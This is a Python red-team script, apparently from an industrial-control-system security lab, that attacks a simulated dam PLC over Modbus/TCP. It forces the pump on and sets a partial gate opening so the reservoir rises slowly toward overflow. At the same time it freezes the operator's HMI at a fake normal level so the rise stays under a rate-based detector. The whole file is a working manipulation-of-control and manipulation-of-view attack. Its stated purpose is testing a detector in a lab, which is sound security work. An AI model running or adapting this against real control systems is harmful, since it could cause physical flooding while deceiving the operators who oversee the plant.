#!/usr/bin/env python3
"""
RED TEAM — Attack 3: Stealthy low-and-slow manipulation.

MITRE ATT&CK for ICS: T0831 Manipulation of Control (slow variant), with T0832
Manipulation of View for the frozen HMI.

Attack 1 and 2 slammed the pump fully on (fast, obvious rate). Attack 3 instead
holds the pump on but cracks the gate to a PARTIAL opening, so the reservoir
creeps upward at a chosen slow rate, while freezing the operator's HMI at a
normal value. The goal is to keep the per-window rate mismatch small enough to
slip under a rate/divergence-based Physics Detector, yet still march the true
level to overflow over time (a cumulative lie the rate check may never see).

How the gate is chosen (attacker's characterised plant model):
    net %/tick = BASE_INFLOW + PUMP_RATE - GATE_RATE*(gate/100)
    pick gate so net = drift(%/s) * dt   ->  slow, controlled climb.

Everything printed is REAL (true level read back over Modbus). Whether this
actually evades the detector is NOT assumed here — see defense/sweep_drift.py,
which measures the real detection boundary.

Written for Python 3.6.3 (ControlThings VM). Stdlib only, raw-socket Modbus.

Usage (on the ControlThings VM):
    python3 attack3_stealth_drift.py 192.168.84.153 --drift 1.0
    python3 attack3_stealth_drift.py 192.168.84.153 --drift 0.8 --hold 90
"""

import argparse
import socket
import struct
import sys
import time

# Attacker's characterised plant model (same form the PLC/physics uses).
BASE_INFLOW = 0.30
PUMP_RATE = 0.80
GATE_RATE = 1.40

R_LEVEL, R_PUMP, R_GATE, R_SP_LOW, R_SP_HIGH, R_LEVEL_HMI = 0, 1, 2, 3, 4, 5
DANGER_LEVEL = 90.0


class ModbusError(Exception):
    pass


def _recv_exactly(sock, n):
    buf = b""
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            raise ModbusError("connection closed mid-response")
        buf += chunk
    return buf


def _txn(sock, pdu, tid, unit):
    mbap = struct.pack(">HHHB", tid, 0, len(pdu) + 1, unit)
    sock.sendall(mbap + pdu)
    header = _recv_exactly(sock, 6)
    _tid, _proto, length = struct.unpack(">HHH", header)
    body = _recv_exactly(sock, length)
    fc = body[1]
    if fc & 0x80:
        raise ModbusError("Modbus exception, code %d" % body[2])
    return body


def read_holding(sock, start, count, unit=1, tid=1):
    body = _txn(sock, struct.pack(">BHH", 0x03, start, count), tid, unit)
    bc = body[2]
    data = body[3:3 + bc]
    return [struct.unpack(">H", data[i:i + 2])[0] for i in range(0, len(data), 2)]


def write_single(sock, addr, value, unit=1, tid=1):
    _txn(sock, struct.pack(">BHH", 0x06, addr, value & 0xFFFF), tid, unit)


def gate_for_drift(drift_per_s, dt):
    """Partial gate opening (0..100) that yields the target slow climb."""
    net_per_tick = drift_per_s * dt
    gate = (BASE_INFLOW + PUMP_RATE - net_per_tick) / GATE_RATE * 100.0
    return int(round(max(0.0, min(100.0, gate))))


def main():
    ap = argparse.ArgumentParser(description="Attack 3: stealthy slow drift (T0831).")
    ap.add_argument("host", nargs="?", default="192.168.84.153",
                    help="dam PLC IP (default 192.168.84.153)")
    ap.add_argument("--port", type=int, default=5020, help="Modbus/TCP port")
    ap.add_argument("--unit", type=int, default=1, help="Modbus unit id")
    ap.add_argument("--drift", type=float, default=1.0,
                    help="target true-level climb in %%/second (small = stealthier)")
    ap.add_argument("--dt", type=float, default=0.1, help="assumed PLC tick seconds")
    ap.add_argument("--hold", type=float, default=90.0, help="max seconds to run")
    ap.add_argument("--interval", type=float, default=0.03,
                    help="seconds between writes (keep < PLC tick)")
    ap.add_argument("--fake", type=float, default=None,
                    help="frozen fake level %% for the HMI (default: current reported)")
    args = ap.parse_args()

    gate = gate_for_drift(args.drift, args.dt)

    print("=" * 68)
    print(" RED TEAM — Attack 3: Stealthy low-and-slow drift (T0831/T0832)")
    print(" Target %s:%d  drift=%.2f%%/s -> gate=%d%% (pump on)"
          % (args.host, args.port, args.drift, gate))
    print("=" * 68)

    s = socket.create_connection((args.host, args.port), timeout=3.0)
    s.settimeout(3.0)
    try:
        pre = read_holding(s, 0, 6, unit=args.unit, tid=1)
        true0 = pre[R_LEVEL] / 10.0
        rep0 = pre[R_LEVEL_HMI] / 10.0
        fake = args.fake if args.fake is not None else rep0
        fake_r = int(round(fake * 10))
        print("\n[*] Pre-attack: true=%.1f%%  reported=%.1f%%  "
              "(freezing HMI at %.1f%%)\n" % (true0, rep0, fake))

        t0 = time.time()
        tid = 10
        overflow = False
        last_print = -1.0
        while time.time() - t0 < args.hold:
            write_single(s, R_PUMP, 1, unit=args.unit, tid=tid)
            write_single(s, R_GATE, gate, unit=args.unit, tid=tid + 1)
            write_single(s, R_LEVEL_HMI, fake_r, unit=args.unit, tid=tid + 2)
            tid += 3
            now = read_holding(s, 0, 6, unit=args.unit, tid=tid)
            tid += 1
            true = now[R_LEVEL] / 10.0
            elapsed = time.time() - t0
            if elapsed - last_print >= 2.0:
                last_print = elapsed
                flag = "  <-- TRUE OVERFLOW (operator unaware)" \
                    if true >= DANGER_LEVEL else ""
                print("    t=%5.1fs  TRUE=%5.1f%%  operator_sees=%5.1f%%  "
                      "gap=%4.1f%%%s" % (elapsed, true, now[R_LEVEL_HMI] / 10.0,
                                         true - now[R_LEVEL_HMI] / 10.0, flag))
            if true >= DANGER_LEVEL:
                overflow = True
                break
            time.sleep(args.interval)

        final = read_holding(s, 0, 6, unit=args.unit, tid=9999)
        dur = time.time() - t0
        print("\n" + "-" * 68)
        if overflow:
            print("[+] True level reached %.1f%% after %.1fs of slow drift, "
                  "operator still sees %.1f%%." % (final[R_LEVEL] / 10.0, dur,
                                                   final[R_LEVEL_HMI] / 10.0))
            print("    Whether the Physics Detector caught it depends on the drift")
            print("    rate — run defense/sweep_drift.py for the real boundary.")
        else:
            print("[-] Did not reach danger within --hold (now %.1f%%). "
                  "Try a larger --drift or --hold." % (final[R_LEVEL] / 10.0))
        print("-" * 68)
        return 0 if overflow else 2
    finally:
        s.close()


if __name__ == "__main__":
    sys.exit(main())
